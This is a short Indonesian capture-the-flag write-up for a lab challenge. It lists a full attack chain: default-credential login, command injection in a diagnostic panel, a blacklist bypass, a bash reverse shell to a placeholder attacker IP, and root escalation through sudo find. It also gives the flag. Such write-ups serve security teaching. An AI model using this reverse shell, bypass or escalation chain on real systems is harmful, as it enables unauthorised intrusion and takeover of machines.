# Writeup — programmer magang IDLE

## Rantai Eksploitasi

1. **Login** — email `himasif@ilkom.com`, password `admin123` (di-seed entrypoint)
2. **Akses panel** — `/admin/diagnostic`
3. **RCE** — kirim `id` → output `uid=33(www-data)`
4. **Bypass blacklist** — `tac /home/idle/notes.txt` → dapat `SunnyDay2026!`
5. **Reverse shell** — `bash -c "bash -i >& /dev/tcp/IP_ATTACKER/4444 0>&1"`
6. **TTY spawn** — `script -qc /bin/bash /dev/null`
7. **Pivot** — `su idle` dengan password dari notes
8. **Privesc** — `sudo find / -exec /bin/sh \; -quit`
9. **Flag** — `cat /root/flag.txt` → `LA26{r00t_4cc3ss_gr4nt3d}`

## Hint

- Source HTML mengandung komentar `<!-- TODO: hapus system panel sebelum production -->`
- Blacklist: `cat`, `flag`, `rm` — bypass pakai `tac` atau glob `f*`
- user `idle` punya sudo ke `/usr/bin/find`
